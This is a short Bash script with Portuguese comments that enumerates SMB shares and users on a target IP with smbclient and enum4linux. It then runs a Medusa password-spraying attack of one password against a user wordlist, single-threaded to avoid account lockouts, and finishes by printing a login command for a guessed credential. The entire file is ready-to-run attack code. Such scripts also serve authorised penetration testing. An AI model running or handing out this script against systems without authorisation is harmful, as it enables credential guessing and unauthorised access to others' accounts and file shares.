#!/bin/bash
# smb_spray.sh
# Enumeração de usuários via SMB e password spraying com Medusa
# Uso: ./smb_spray.sh <IP_DO_ALVO> <SENHA_UNICA>

if [ -z "$1" ] || [ -z "$2" ]; then
  echo "Uso: $0 <IP_DO_ALVO> <SENHA_UNICA>"
  exit 1
fi

TARGET_IP="$1"
PASSWORD="$2"
USERS="../wordlists/usuarios_smb.txt"

echo "[*] Enumerando compartilhamentos e usuários SMB em $TARGET_IP..."
smbclient -L "//$TARGET_IP" -N
echo
echo "[*] Enumeração detalhada (enum4linux)..."
enum4linux -a "$TARGET_IP"

echo
echo "[*] Iniciando password spraying: 1 senha ($PASSWORD) contra múltiplos usuários..."
echo "[*] Thread única (-t 1) para reduzir o risco de bloqueio de contas."
medusa -h "$TARGET_IP" -U "$USERS" -p "$PASSWORD" -M smbnt -t 1

echo "[*] Ataque finalizado. Para validar manualmente um acesso bem-sucedido, use:"
echo "    smbclient //$TARGET_IP/<compartilhamento> -U <usuario>%$PASSWORD"
